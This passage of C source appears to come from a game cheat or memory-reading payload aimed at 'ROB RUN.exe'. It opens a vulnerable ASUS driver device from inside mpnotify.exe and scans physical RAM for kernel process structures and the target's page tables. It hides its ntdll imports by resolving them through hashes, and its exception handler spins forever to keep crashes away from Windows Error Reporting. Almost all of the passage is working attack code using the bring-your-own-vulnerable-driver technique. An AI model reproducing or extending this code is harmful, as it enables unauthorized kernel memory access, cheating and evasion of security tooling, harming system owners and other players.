    u8 blk[528];
    if (!read_kernel_va(ctx, ops, cr3, ptr, blk, sizeof(blk)))
        return 0;
    u32 cnt = *(u32*)blk;
    if (cnt == 0 || cnt > 32) return 0;
    u64 total_limit = ram_upper ? ram_upper / 0x1000 : 0;
    u64 sum = 0, prev_end = 0;
    int n = 0;
    for (u32 i = 0; i < cnt; i++) {
        u64 b = *(u64*)(blk + 16 + 16 * i);
        u64 c = *(u64*)(blk + 24 + 16 * i);
        if (c == 0 || b < prev_end || b >= 0x10000000ull || c > 0x10000000ull)
            return 0;
        prev_end = b + c;
        sum += c;
        if (n < max_ranges) {
            bases[n] = b * 0x1000ull;
            sizes[n] = c * 0x1000ull;
            n++;
        }
    }
    if (total_limit && (sum > total_limit || sum < total_limit / 2))
        return 0;
    return n;
}

static u64 validate_system_cr3_candidate(engine_ctx* ctx, engine_ops* ops,
                                         u64 nt_base, u32 psi_rva, u64 cr3) {
    if (cr3 == 0 || (cr3 & 0xFFFFFF0000000FFFull) != 0 ||
        (ctx->phys_upper && cr3 >= ctx->phys_upper))
        return 0;

    u64 pa = 0;
    u8 mz[2] = { 0, 0 };
    if (!walk_validated(ctx, ops, cr3, nt_base, &pa) || pa == 0 ||
        engine_phys_copy(ctx, ops, pa, mz, 2, 0) != ENGINE_OK ||
        mz[0] != 'M' || mz[1] != 'Z')
        return 0;

    u64 sys_eproc = 0, sys_dtb = 0;
    if (!read_kernel_va(ctx, ops, cr3, nt_base + psi_rva,
                        &sys_eproc, 8) || !is_kernel_va(sys_eproc) ||
        !read_kernel_va(ctx, ops, cr3, sys_eproc + EPROC_DTB,
                        &sys_dtb, 8) || (sys_dtb & ROBRUN_PAGE_MASK) != cr3)
        return 0;

    u32 pid = 0;
    char name[8];
    static const char system_name[8] = { 'S','y','s','t','e','m',0,0 };
    if (!read_kernel_va(ctx, ops, cr3, sys_eproc + EPROC_PID, &pid, 4) ||
        pid != 4 ||
        !read_kernel_va(ctx, ops, cr3, sys_eproc + EPROC_NAME, name, 8) ||
        mem_cmp(name, system_name, 8) != 0)
        return 0;

    g_sys_eproc = sys_eproc;
    return cr3;
}

static u64 find_system_cr3_low_stub(engine_ctx* ctx, engine_ops* ops,
                                    u64 nt_base, u32 psi_rva) {
    __declspec(align(64)) static u8 stub[0x90000];
    if (engine_phys_copy(ctx, ops, 0, stub, sizeof(stub), 0) != ENGINE_OK)
        return 0;

    /* PROCESSOR_START_BLOCK: page-start JMP plus kernel processor-state VA. */
    int found_stub = 0;
    for (u64 off = 0; off + 0xA8 <= sizeof(stub); off += 0x1000) {
        u64 jmp = 0, state = 0, cr3 = 0;
        mem_copy(&jmp, stub + off, 8);
        mem_copy(&state, stub + off + 0x70, 8);
        if ((jmp & 0xFFFFFFFFFFFF00FFull) != 0x00000001000600E9ull ||
            (state & 0xFFFFF80000000000ull) != 0xFFFFF80000000000ull)
            continue;

        found_stub = 1;
        mem_copy(&cr3, stub + off + 0xA0, 8);
        u64 valid = validate_system_cr3_candidate(ctx, ops, nt_base,
                                                  psi_rva, cr3);
        if (valid)
            return valid;
    }
    if (found_stub)
        return 0;

    for (u64 off = 0; off + 8 <= sizeof(stub); off += 8) {
        u64 cr3 = 0;
        mem_copy(&cr3, stub + off, 8);
        u64 valid = validate_system_cr3_candidate(ctx, ops, nt_base,
                                                  psi_rva, cr3);
        if (valid)
            return valid;
    }
    return 0;
}

/* ---- ARTIC-faithful System-EPROCESS bootstrap ----
   Scan the RAM ranges in large spans; every structural check runs inside
   the span buffer (zero extra IOCTLs). Only structural candidates get a
   DTB validation, and the live psi pointer must resolve back to the exact
   physical position of the candidate — that kills stale-pool copies. */
static u64 find_system_eprocess(engine_ctx* ctx, engine_ops* ops,
                                u64 nt_base, u32 psi_rva,
                                const wchar_t* tgt_wname, u32 tgt_pid,
                                u64* tgt_dtb_out, u64* tgt_eproc_phys_out,
                                u64* tgt_base_out, u64* tgt_peb_out) {
    #define SCAN_SPAN 0x100000ull
    #define SCAN_MAX_RANGES 64
    __declspec(align(64)) static u8 span[SCAN_SPAN];
    u64 bases[SCAN_MAX_RANGES], sizes[SCAN_MAX_RANGES];
    int n = 0;
    /* this lab box's authoritative MmPhysicalMemoryBlock, recovered from
       the bugcheck dump (base/count in 4KB pages): the gaps between runs
       are MMIO/reserved and must never be mapped (hardware_ram bugcheck) */
    static const struct { unsigned int base; unsigned int count; } mm_runs[9] = {
        { 0x130000u, 0x18000u },   /* hot zone: kernel pool lives here */
        { 0x00009Fu, 0x000100u },
        { 0x0099FFu, 0x00A000u },
        { 0x00A210u, 0x00DF0u },
        { 0x00B021u, 0x60044u },
        { 0x785FFu,  0x019FAu },
        { 0x79FFCu,  0x00004u },
        { 0x100000u, 0x757000u },
        { 0x7CA3D0u, 0x000001u },
    };
    n = 9;
    for (int i = 0; i < n; i++) {
        bases[i] = (u64)mm_runs[i].base * 0x1000ull;
        sizes[i] = (u64)mm_runs[i].count * 0x1000ull;
    }

    u32 candidates = 0, last_fail = 0, span_fails = 0, spans = 0;
    int last_span_err = 0;
    u64 last_cand = 0;
    u64 sys_dtb_found = 0;
    for (int pass = 0; pass < 2 && !sys_dtb_found; pass++) {
    if (pass == 1) {
        /* per-boot layout drift (ReBAR apertures move): full sweep over the
           hardware range; the identity window serves every read with no
           map/unmap churn, so MMIO reads are tolerated */
        u64 top = g_ram_upper;
        if (top > 0x1000000000ull) top = 0x1000000000ull;   /* up to 64 GB */
        n = 1;
        bases[0] = 0x100000;
        sizes[0] = (top > 0x100000) ? (top - 0x100000) : 0;
        if (g_prm)
            g_prm->out_pattern[22] = 0xBB;   /* fallback sweep engaged */
    }
    for (int r = 0; r < n; r++) {
        u64 range_end = bases[r] + sizes[r];
        for (u64 pa = bases[r]; pa + 0x1000 <= range_end; ) {
            u64 cur = range_end - pa;
            if (cur > SCAN_SPAN) cur = SCAN_SPAN;
            spans++;
            {
                int src = engine_phys_copy(ctx, ops, pa, span, cur, 0);
                if (src != ENGINE_OK) {
                    span_fails++;
                    last_span_err = src;
                    if (g_prm) {
                        mem_copy((u8*)g_prm->out_dbg + 1, &span_fails, 4);
                        g_prm->out_dbg[5] = (u8)(-src);
                        mem_copy((u8*)g_prm->out_dbg + 6, &pa, 4);
                    }
                    pa += cur;
                    continue;
                }
            }
            /* 16-byte aligned EPROCESS candidates anywhere in the span
               (page-crossing objects handled naturally inside the span) */
            for (u64 off = 0; off + EPROC_HEAD <= cur; off += 16) {
                const u8* q = span + off;
                /* target capture is independent of the System candidate below */
                if (*tgt_dtb_out == 0 && tgt_wname[0]) {
                    char wname[16];
                    u64 wl = 0;
                    for (; tgt_wname[wl] && wl < 15; wl++) {
                        char c = (char)tgt_wname[wl];
                        if (c >= 'A' && c <= 'Z') c = (char)(c + 32);
                        wname[wl] = c;
                    }
                    wname[wl] = 0;
                    int wok = 1;
                    for (u64 c = 0; c <= wl; c++) {
                        char got = q[EPROC_NAME + c];
                        if (got >= 'A' && got <= 'Z') got = (char)(got + 32);
                        if (got != wname[c]) { wok = 0; break; }
                    }
                    if (wok && (!tgt_pid ||
                                *(const u32*)(q + EPROC_PID) == tgt_pid)) {
                        u64 tdtb = *(const u64*)(q + EPROC_DTB);
                        if (tdtb != 0 && (tdtb & 0xFFF) == 0 && (tdtb >> 52) == 0) {
                            tdtb &= ROBRUN_PAGE_MASK;
                            u64 live2 = 0, pa3 = 0;
                            u8 mz3[2] = { 0, 0 };
                            if (engine_phys_copy(ctx, ops, tdtb + 0xFF8, &live2, 8, 0)
                                == ENGINE_OK && live2 != 0 &&
                                walk_validated(ctx, ops, tdtb, nt_base, &pa3) &&
                                pa3 != 0 &&
                                engine_phys_copy(ctx, ops, pa3, mz3, 2, 0) == ENGINE_OK &&
                                mz3[0] == 'M' && mz3[1] == 'Z') {
                                u64 base = 0, peb = 0;
                                if (validate_target_image(ctx, ops, tdtb, q,
                                                          &base, &peb)) {
                                    *tgt_dtb_out = tdtb;
                                    if (tgt_eproc_phys_out) *tgt_eproc_phys_out = pa + off;
                                    if (tgt_base_out) *tgt_base_out = base;
                                    if (tgt_peb_out) *tgt_peb_out = peb;
                                    if (g_prm)
                                        g_prm->out_dbg[44] = 0xE2;
                                }
                            }
                        }
                    }
                }
                /* name "System" at +0x338 (rest of the 16-byte field zero) */
                if (q[EPROC_NAME]     != 'S' || q[EPROC_NAME + 1] != 'y' ||
                    q[EPROC_NAME + 2] != 's' || q[EPROC_NAME + 3] != 't' ||
                    q[EPROC_NAME + 4] != 'e' || q[EPROC_NAME + 5] != 'm' ||
                    q[EPROC_NAME + 6] != 0   || q[EPROC_NAME + 7] != 0)
                    continue;
                if (*(const u32*)(q + EPROC_PID) != 4)
                    continue;
                u64 dtb = *(const u64*)(q + EPROC_DTB);
                if (dtb == 0 || (dtb & 0xFFF) != 0 || (dtb >> 52) != 0)
                    continue;
                u64 flink = *(const u64*)(q + EPROC_LINKS);
                u64 blink = *(const u64*)(q + EPROC_LINKS + 8);
                if (!is_kernel_va(flink) || !is_kernel_va(blink))
                    continue;
                candidates++;
                last_cand = pa + off;
                if (g_prm)
                    mem_copy((void*)g_prm->out_pattern, &last_cand, 8);

                /* validate the DTB: the kernel base must translate to MZ */
                g_walk_fail = 0;
                if (g_prm)
                    mem_copy((u8*)g_prm->out_pattern + 16, &dtb, 8);
                u64 pa2 = 0;
                if (!walk_validated(ctx, ops, dtb, nt_base, &pa2) || pa2 == 0) {
                    last_fail = 1; continue;
                }
                u8 mz[2] = {0, 0};
                if (engine_phys_copy(ctx, ops, pa2, mz, 2, 0) != ENGINE_OK) {
                    last_fail = 2; continue;
                }
                if (mz[0] != 'M' || mz[1] != 'Z') { last_fail = 3; continue; }

                /* PsInitialSystemProcess must read back a kernel VA */
                u64 sysva = 0;
                if (!walk_validated(ctx, ops, dtb, nt_base + psi_rva, &pa2) ||
                    pa2 == 0) { last_fail = 4; continue; }
                if (engine_phys_copy(ctx, ops, pa2, &sysva, 8, 0) != ENGINE_OK ||
                    !is_kernel_va(sysva)) { last_fail = 5; continue; }

                /* and the psi value must resolve back to this exact spot —
                   stale pool copies fail here */
                u64 spa = 0;
                if (!walk_validated(ctx, ops, dtb, sysva, &spa) ||
                    spa != pa + off) { last_fail = 6; continue; }

                if (g_prm) {
                    g_prm->out_read_crc = candidates;
                    mem_copy((void*)g_prm->out_pattern, &sysva, 8);
                }
                g_sys_eproc = sysva;
                sys_dtb_found = dtb & ROBRUN_PAGE_MASK;
                /* keep sweeping for the target's EPROCESS unless this was
                   the fallback pass (the ranges already cover everything) */
            }
            if (g_prm)
                g_prm->out_ioctl_pairs = (u32)((pa >> 12) & 0xFFFFFFFFu);
            pa += cur;
        }
    }
    }   /* pass */
    if (g_prm) {
        g_prm->out_read_crc = candidates | (last_fail << 24);
        mem_copy((u8*)g_prm->out_pattern, &last_cand, 8);
        mem_copy((u8*)g_prm->out_pattern + 8, &last_fail, 4);
        u32 sp[2] = { spans, span_fails };
        mem_copy((u8*)g_prm->out_dbg + 11, &sp, 8);
        g_prm->out_dbg[15] = (u8)(-last_span_err);
    }
    return sys_dtb_found;
    #undef SCAN_SPAN
    #undef SCAN_MAX_RANGES
}

/* ---- runtime EPROCESS layout derivation (offset set differs per build:
   ring1-amd is 26200, ENZO is 26300 — never trust fixed offsets) ---- */
static u32 g_off_dtb, g_off_pid, g_off_links, g_off_name;
static u64 nt_base_of_dtb;
static u64 tgt_dtb_found, tgt_eproc_phys, tgt_base_found, tgt_peb_found;
static int derive_layout(engine_ctx* ctx, engine_ops* ops, u64 sys_va) {
    static u8 ebuf[0x800];
    if (g_prm) g_prm->out_dbg[34] = 10;
    if (!read_kernel_va(ctx, ops, g_sys_cr3, sys_va, ebuf, sizeof(ebuf)))
        return 0;
    if (g_prm) g_prm->out_dbg[34] = 20;

    u32 off_dtb = 0, off_name = 0, off_links = 0, off_pid = 0;
    u64 dtb = 0;
    for (u32 off = 0; off + 8 <= 0x200; off += 8) {
        u64 v;
        mem_copy(&v, ebuf + off, 8);
        if (v == 0 || (v & 0xFFF) != 0 || (v >> 52) != 0)
            continue;
        u64 pa2 = 0;
        if (!walk_validated(ctx, ops, v, nt_base_of_dtb, &pa2) || pa2 == 0)
            continue;
        u8 mz[2] = { 0, 0 };
        if (engine_phys_copy(ctx, ops, pa2, mz, 2, 0) != ENGINE_OK)
            continue;
        if (mz[0] != 'M' || mz[1] != 'Z')
            continue;
        off_dtb = off;
        dtb = v;
        break;
    }
    if (off_dtb == 0 || dtb == 0) { if (g_prm) g_prm->out_dbg[34] = 30; return 0; }
    if (g_prm) g_prm->out_dbg[34] = 40;

    for (u32 off = 0; off + 7 < 0x800; off++) {
        if (ebuf[off] == 'S' && ebuf[off+1] == 'y' && ebuf[off+2] == 's' &&
            ebuf[off+3] == 't' && ebuf[off+4] == 'e' && ebuf[off+5] == 'm' &&
            ebuf[off+6] == 0) {
            off_name = off;
            break;
        }
    }
    if (off_name == 0) { if (g_prm) g_prm->out_dbg[34] = 35; return 0; }

    for (u32 off = 0x40; off + 16 <= 0x800; off += 8) {
        u64 fl, bl;
        off_pid = 0;
        mem_copy(&fl, ebuf + off, 8);
        mem_copy(&bl, ebuf + off + 8, 8);
        if (!is_kernel_va(fl) || !is_kernel_va(bl))
            continue;
        u64 next = fl - off;
        if (next == sys_va)
            continue;
        /* session space is not mapped in System's CR3 on 26H2, so neighbor
           reads are unreliable here — gate on UniqueProcessId == 4 just
           below the pair instead (specific to ActiveProcessLinks) */
        u32 p2 = 0;
        for (int po = (int)off - 4; po >= 0; po -= 4) {
            mem_copy(&p2, ebuf + po, 4);
            if (p2 == 4) { off_pid = (u32)po; break; }
        }
        if (off_pid == 0)
            continue;
        off_links = off;
        break;
    }
    if (off_links == 0) {
        if (g_prm) {
            g_prm->out_dbg[34] = 50;
            mem_copy((u8*)g_prm->out_pattern, ebuf + 0x1C0, 64);
        }
        return 0;
    }
    if (off_pid == 0) { if (g_prm) g_prm->out_dbg[34] = 60; return 0; }

    g_off_dtb = off_dtb;
    g_off_name = off_name;
    g_off_links = off_links;
    g_off_pid = off_pid;
    if (g_prm) {
        g_prm->out_dbg[35] = (u8)off_dtb;
        g_prm->out_dbg[36] = (u8)off_links;
        g_prm->out_dbg[37] = (u8)off_name;
        g_prm->out_dbg[38] = (u8)off_pid;
    }
    return 1;
}

/* one ActiveProcessLinks pass finds the host (by pid) and the target (by
   name). Returns bit 1 = host found, bit 2 = target found. */
static int walk_processes(engine_ctx* ctx, engine_ops* ops,
                          u32 host_pid, u32 tgt_pid, const wchar_t* wname,
                          u64* host_eproc, u64* host_dtb,
                          u64* tgt_eproc, u64* tgt_dtb, u64* tgt_base,
                          u64* tgt_peb, u32* out_tgt_pid) {
    char want[32];
    u64 want_len = 0;
    for (; wname[want_len] && want_len < 15; want_len++) {
        char c = (char)wname[want_len];
        if (c >= 'A' && c <= 'Z') c = (char)(c + 32);
        want[want_len] = c;
    }
    want[want_len] = 0;

    int have_host = (host_pid == 0) ? 1 : 0;
    int have_tgt = (tgt_pid == 0xFFFFFFFFu || want_len == 0) ? 1 : 0;
    u32 steps = 0, read_fail = 0;
    u64 cr3s[4] = { g_sys_cr3, 0, 0, 0 };   /* session-isolation bridge */
    for (int dir = 0; dir < 2 && !(have_host && have_tgt); dir++) {
    u64 cur = g_sys_eproc;
    for (int i = 0; i < 4096 && !(have_host && have_tgt); i++) {
        u64 flink = 0;
        int okread = 0;
        for (int rtry = 0; rtry < 3 && !okread; rtry++)
            okread = read_kernel_va(ctx, ops, g_sys_cr3,
                                    cur + EPROC_LINKS + (dir ? 8 : 0), &flink, 8);
        if (!okread) {
            /* fallback walks: fresh walker, then RAM-guarded walker, then a
               forced temp map (identity-path hiccups) */
            u64 pa = 0;
            if (walk_validated(ctx, ops, g_sys_cr3,
                               cur + g_off_links + (dir ? 8 : 0), &pa) && pa) {
                if (g_prm)
                    mem_copy((u8*)g_prm->out_dbg + 25, &pa, 8);
                if (engine_phys_copy(ctx, ops, pa, &flink, 8, 0) == ENGINE_OK) {
                    okread = 1;
                } else {
                    u64 saved_iv = ctx->identity_va;
                    int rcw;
                    ctx->identity_va = 0;
                    rcw = engine_phys_copy(ctx, ops, pa, &flink, 8, 0);
                    ctx->identity_va = saved_iv;
                    if (rcw == ENGINE_OK) okread = 1;
                }
            }
        }
        if (!okread) { read_fail = (u8)(0x40 | (dir << 4) | 1); break; }
        if (!is_kernel_va(flink)) { read_fail = (u8)(0x40 | (dir << 4) | 2); break; }
        steps++;
        u64 eproc = flink - g_off_links;
        if (eproc == g_sys_eproc)
            break;
        cur = eproc;
        u8 head[EPROC_HEAD];
        {
            int hok = 0;
            for (int ci = 0; ci < 4 && !hok; ci++)
                if (cr3s[ci])
                    hok = read_kernel_va(ctx, ops, cr3s[ci], eproc, head, sizeof(head));
            if (!hok) continue;
        }
        u32 pid; mem_copy(&pid, head + g_off_pid, 4);
        u64 dtb;  mem_copy(&dtb, head + g_off_dtb, 8);
        if (dtb == 0 || (dtb >> 52) != 0)
            continue;
        /* adopt this process's tables for the session-space neighbours */
        {
            u64 d = dtb & ROBRUN_PAGE_MASK;
            int have = 0;
            for (int ci = 0; ci < 4; ci++)
                if (cr3s[ci] == d) { have = 1; break; }
            if (!have) {
                for (int ci = 3; ci > 0; ci--)
                    cr3s[ci] = cr3s[ci - 1];
                cr3s[1] = d;
            }
        }
        /* liveness: a live process's PML4 holds the kernel-image entry
           (0x1FF) — a torn-down process leaves a zeroed page behind */
        {
            u64 live = 0;
            if (engine_phys_copy(ctx, ops, (dtb & ROBRUN_PAGE_MASK) + 0xFF8,
                                 &live, 8, 0) != ENGINE_OK || live == 0)
                continue;   /* dead, torn down, or unreadable: keep walking */
        }
        if (!have_host && pid == host_pid) {
            if (host_eproc) *host_eproc = eproc;
            if (host_dtb) *host_dtb = dtb & ROBRUN_PAGE_MASK;
            have_host = 1;
        }
        if (!have_tgt) {
            const char* nm = (const char*)(head + g_off_name);
            int ok = 1;
            for (u64 c = 0; c <= want_len; c++) {
                char got = nm[c];
                if (got >= 'A' && got <= 'Z') got = (char)(got + 32);
                char w = (c < want_len) ? want[c] : 0;
                if (got != w) { ok = 0; break; }
            }
            if (ok && tgt_pid != 0 && pid != tgt_pid)
                ok = 0;   /* same name, wrong instance */
            u64 base = 0, peb = 0;
            if (ok && !validate_target_image(ctx, ops, dtb, head, &base, &peb)) {
                if (g_prm)
                    mem_copy((u8*)g_prm->out_pattern + 8, &eproc, 8);
                continue;
            }
            if (ok) {
                if (tgt_eproc) *tgt_eproc = eproc;
                if (tgt_dtb) *tgt_dtb = dtb & ROBRUN_PAGE_MASK;
                if (tgt_base) *tgt_base = base;
                if (tgt_peb) *tgt_peb = peb;
                if (out_tgt_pid) *out_tgt_pid = pid;
                have_tgt = 1;
            }
        }
    }
    }   /* direction */
    if (g_prm) {
        mem_copy((u8*)g_prm->out_dbg + 20, &steps, 4);
        g_prm->out_dbg[24] = (u8)(read_fail ? read_fail : (host_pid ? 0x10 : 0x20));
    }
    return (have_host ? 1 : 0) | (have_tgt ? 2 : 0);
}

static void target_detach(void) {
    g_target_bound = 0;
    g_tgt_cr3 = 0;
    g_marker_va = 0;
    g_marker_size = 0;
    g_ctx.pml4_base2 = 0;
    g_ctx.generation++;
    mem_set(g_ctx.cached_pml4, 0, sizeof(g_ctx.cached_pml4));
    engine_cache_init(&g_cache);
    if (g_prm) {
        g_prm->target_pid = 0;
        g_prm->marker_va = 0;
        g_prm->marker_size = 0;
        g_prm->reserved3 = 0;
        g_prm->reserved4 = 0;
        g_prm->out_target_cr3 = 0;
        g_prm->out_target_eproc = 0;
        g_prm->out_target_base = 0;
        g_prm->out_target_active = 0;
    }
    feat_target_reset();
}

static int target_bind(u32 pid, u64 eproc, u64 dtb, u64 base, u64 peb) {
    if (!g_prm || !pid || !dtb) return 0;
    dtb &= ROBRUN_PAGE_MASK;
    mem_set(g_ctx.cached_pml4, 0, sizeof(g_ctx.cached_pml4));
    if (engine_phys_copy(&g_ctx, &g_ops, dtb,
                         g_ctx.cached_pml4, 0x1000, 0) != ENGINE_OK)
        return 0;

    g_tgt_cr3 = dtb;
    g_ctx.pml4_base2 = dtb;
    g_ctx.generation++;
    engine_cache_init(&g_cache);
    g_cache.cr3 = dtb;
    g_cache.generation = g_ctx.generation;

    g_prm->target_pid = pid;
    g_prm->reserved4 = (u32)peb;
    g_prm->reserved3 = (u32)(peb >> 32);
    g_prm->out_target_cr3 = dtb;
    g_prm->out_target_eproc = eproc;
    g_prm->out_target_base = base;
    g_prm->out_target_active = 1;
    g_prm->out_reattach_count++;
    g_target_bound = 1;
    fdiag_set_context(g_prm->out_self_cr3, dtb, pid,
                      g_ctx.phys_upper, g_ctx.identity_va, g_ctx.identity_size);
    return 1;
}

static int target_pml4_live(void) {
    if (!g_target_bound || !g_prm || !g_prm->target_pid || !g_tgt_cr3) return 0;

    /* Fast physical check: a torn-down process zeroes PML4[0x1FF] (kernel entry) */
    u64 live = 0;
    if (engine_phys_copy(&g_ctx, &g_ops, (g_tgt_cr3 & ROBRUN_PAGE_MASK) + 0xFF8,
                         &live, 8, 0) != ENGINE_OK || live == 0)
        return 0;
    return 1;
}

/* Pick the most recently launched matching process (largest CreateTime) via
   SystemProcessInformation (class 5). Handles launchers/stubs (e.g. an older
   parent ROB RUN.exe) that stay alive alongside the newly spawned game, and
   also reports whether cur_pid is still alive in the process table. */
static u32 find_newest_target_pid(const wchar_t* wname, u32 cur_pid, int* out_cur_alive) {
    if (out_cur_alive) *out_cur_alive = 0;
    if (!p_NtQuerySystemInformation || !wname || !wname[0]) return 0;

    __declspec(align(64)) static u8 proc_buf[0x180000];
    u32 needed = 0;
    NTSTATUS st = p_NtQuerySystemInformation(5, proc_buf, sizeof(proc_buf), &needed);
    if (st < 0) {
        if (out_cur_alive && cur_pid) *out_cur_alive = 1; /* syscall error: assume alive */
        return 0;
    }

    u32 best_pid = 0;
    u64 best_ct = 0;
    u32 off = 0;
    for (;;) {
        const u8* ent = proc_buf + off;
        if (off + 0x60 > sizeof(proc_buf)) break;
        u32 next_off = *(const u32*)(ent + 0x00);
        u64 create_time   = *(const u64*)(ent + 0x20);
        u16 img_len_bytes = *(const u16*)(ent + 0x38);
        u64 img_buf_ptr   = *(const u64*)(ent + 0x40);
        u32 pid           = (u32)*(const u64*)(ent + 0x50);

        if (pid && img_buf_ptr && img_len_bytes > 0) {
            const wchar_t* img = (const wchar_t*)(u64)img_buf_ptr;
            u32 wchars = img_len_bytes / 2;
            u32 i = 0;
            int eq = 1;
            for (; i < wchars && wname[i]; i++) {
                wchar_t a = img[i], b = wname[i];
                if (a >= L'A' && a <= L'Z') a = (wchar_t)(a + 32);
                if (b >= L'A' && b <= L'Z') b = (wchar_t)(b + 32);
                if (a != b) { eq = 0; break; }
            }
            if (eq && i == wchars && wname[i] == 0) {
                if (cur_pid && pid == cur_pid && out_cur_alive)
                    *out_cur_alive = 1;
                if (!best_pid || create_time > best_ct) {
                    best_pid = pid;
                    best_ct = create_time;
                }
            }
        }
        if (next_off == 0) break;
        off += next_off;
    }
    return best_pid;
}

void payload_target_watch(u32 now_ms) {
    if (!g_prm || !g_params) return;
    if ((u32)(now_ms - g_target_watch_ms) < 1000u) return;
    g_target_watch_ms = now_ms;

    int cur_alive = 0;
    u32 newest_pid = find_newest_target_pid((const wchar_t*)g_prm->target_name,
                                            g_target_bound ? g_prm->target_pid : 0,
                                            &cur_alive);
    if (g_target_bound && cur_alive && target_pml4_live()) {
        if (newest_pid && newest_pid != g_prm->target_pid) {
            target_detach();
        } else {
            return;
        }
    } else if (g_target_bound) {
        target_detach();
    }

    u64 eproc = 0, dtb = 0, base = 0, peb = 0;
    u32 pid = 0;
    int found = walk_processes(&g_ctx, &g_ops, 0, newest_pid,
                               (const wchar_t*)g_prm->target_name, 0, 0,
                               &eproc, &dtb, &base, &peb, &pid);
    if (!found && newest_pid) {
        found = walk_processes(&g_ctx, &g_ops, 0, 0,
                               (const wchar_t*)g_prm->target_name, 0, 0,
                               &eproc, &dtb, &base, &peb, &pid);
    }
    if (found & 2) target_bind(pid, eproc, dtb, base, peb);
}

/* vectored crash logger: any severe exception records code / RIP / fault
   type / fault VA / thread / one stack qword into the params block so a
   dead host always explains itself; then lets dispatch continue */
static long veh_crash_logger(void* eptr) {
    u64 rec = *(volatile u64*)eptr;   /* EXCEPTION_POINTERS.ExceptionRecord */
    u64 cxr = *(volatile u64*)((u8*)eptr + 8); /* ContextRecord */
    if (rec) {
        volatile u8* r = (volatile u8*)rec;
        u32 code = *(volatile u32*)(r + 0);
        if (code & 0x80000000u) {
            if (g_prm) {
                u64 rip = *(volatile u64*)(r + 0x10);
                u32 inf0 = *(volatile u32*)(r + 0x20);
                u64 inf1 = *(volatile u64*)(r + 0x28);
                u64 rsp = cxr ? *(volatile u64*)((u8*)cxr + 0x98) : 0;
                u64 stk0 = 0, stk1 = 0;
                if (rsp) mem_copy(&stk0, (void*)rsp, 8);
                if (rsp) mem_copy(&stk1, (void*)(rsp + 8), 8);
                u32 tid = *(volatile u32*)((u8*)__readgsqword(0x30) + 0x48);
                u8* dbg = (u8*)g_prm->out_pattern;
                mem_set(dbg, 0, 40);
                mem_copy(dbg + 0, &code, 4);
                mem_copy(dbg + 4, &rip, 8);
                mem_copy(dbg + 12, &inf0, 4);
                mem_copy(dbg + 16, &inf1, 8);
                mem_copy(dbg + 24, &tid, 4);
                mem_copy(dbg + 28, &stk0, 8);
                mem_copy(dbg + 36, &stk1, 4);
                g_prm->out_status = 0xEE;
                g_prm->out_done = 1;
            }
            /* Never allow mpnotify.exe to terminate or enter Windows Error Reporting!
               Spin/yield forever on this thread because the process owns a raw PML4 entry. */
            for (;;) _mm_pause();
        }
    }
    return 0;  /* EXCEPTION_CONTINUE_SEARCH */
}

/* ---- init ---- */
static void payload_fail(robrun_params* prm, u32 status) {
    if (prm) {
        prm->out_status = status;
        prm->out_done = 1;
    }
    if (status == ROBRUN_STATUS_NO_MUTEX) {
        return;
    }
    if (!g_gui_started) {
        g_gui_started = 1;
        gui_start(pe_export_by_hash, fnv1a_lower);
    }
}

static void payload_body(robrun_params* prm) {
    u8 pattern[64];
    u8 written[64];

    prm->out_status = ROBRUN_STATUS_INIT;
    g_ram_upper = prm->ram_upper;
    if (g_ram_upper < 0x1200000000ull) g_ram_upper = 0x1200000000ull; /* 72 GiB physical ceiling */
    g_prm = prm;
    if (prm->host_peb == 0) { payload_fail(prm, ROBRUN_STATUS_NO_DEVICE); return; }

    /* 1. resolve ntdll exports by hash */
    u64 ntdll = find_ntdll_base();
    prm->out_status = 103;                 /* ntdll lookup done */
    if (!ntdll) { payload_fail(prm, ROBRUN_STATUS_NO_DEVICE); return; }
    p_RtlInitUnicodeString  = (fn_RtlInitUnicodeString)pe_export_by_hash(ntdll, fnv1a_lower("RtlInitUnicodeString"));
    p_NtCreateMutant        = (fn_NtCreateMutant)pe_export_by_hash(ntdll, fnv1a_lower("NtCreateMutant"));
    p_NtOpenFile            = (fn_NtOpenFile)pe_export_by_hash(ntdll, fnv1a_lower("NtOpenFile"));
    p_NtDeviceIoControlFile = (fn_NtDeviceIoControlFile)pe_export_by_hash(ntdll, fnv1a_lower("NtDeviceIoControlFile"));
    p_NtReadFile            = (fn_NtReadFile)pe_export_by_hash(ntdll, fnv1a_lower("NtReadFile"));
    p_NtQuerySystemInformation = (fn_NtQuerySystemInformation)
        pe_export_by_hash(ntdll, fnv1a_lower("NtQuerySystemInformation"));
    p_NtClose               = (fn_NtClose)pe_export_by_hash(ntdll, fnv1a_lower("NtClose"));
    if (!p_RtlInitUnicodeString || !p_NtCreateMutant || !p_NtOpenFile ||
        !p_NtDeviceIoControlFile || !p_NtReadFile ||
        !p_NtQuerySystemInformation || !p_NtClose) {
        payload_fail(prm, ROBRUN_STATUS_NO_DEVICE);
        return;
    }
    p_RtlAddVEH = (fn_RtlAddVectoredExceptionHandler)
        pe_export_by_hash(ntdll, fnv1a_lower("RtlAddVectoredExceptionHandler"));
    if (p_RtlAddVEH)
        p_RtlAddVEH(1, veh_crash_logger);
    prm->out_status = 109;
    if (!resolve_ntdata_payload(prm) && (prm->nt_base == 0 || prm->psi_rva == 0)) {
        payload_fail(prm, ROBRUN_STATUS_NO_SELF);
        return;
    }
    prm->out_status = 112;

    /* 2. single-instance mutex "Local\IgniteRobRunPhysicalMap" */
    {
        static const u16 mutex_nt[] = {
            '\\','B','a','s','e','N','a','m','e','d','O','b','j','e','c','t','s','\\',
            'L','o','c','a','l','\\','I','g','n','i','t','e','R','o','b','R','u','n',
            'P','h','y','s','i','c','a','l','M','a','p', 0
        };
        UNICODE_STRING64 un;
        un.pad = 0;
        p_RtlInitUnicodeString(&un, mutex_nt);
        OBJATTR64 oa;
        mem_set(&oa, 0, sizeof(oa));
        oa.Length = 0x30;
        oa.Attributes = 0x40; /* OBJ_CASE_INSENSITIVE */
        oa.ObjectName = (u64)&un;
        u64 mutant = 0;
        NTSTATUS st = p_NtCreateMutant(&mutant, 0x1F0001u /* MUTANT_ALL_ACCESS */, &oa, 0);
        if (st == (NTSTATUS)0xC0000035u /* STATUS_OBJECT_NAME_COLLISION == 183 */) {
            if (mutant) p_NtClose(mutant);
            payload_fail(prm, ROBRUN_STATUS_NO_MUTEX);
            return;
        }
        if (st != (NTSTATUS)0xC0000035u && (st < 0 || mutant == 0)) {
            payload_fail(prm, ROBRUN_STATUS_NO_MUTEX);
            return;
        }
        g_mutex = mutant;
    }
    prm->out_status = 110;

    /* 3. open \??\Asusgio2 from inside mpnotify (ARTIC's caller-gate path) */
    {
        static const u16 dev[] = { '\\','?','?','\\','A','s','u','s','g','i','o','2', 0 };
        UNICODE_STRING64 un;
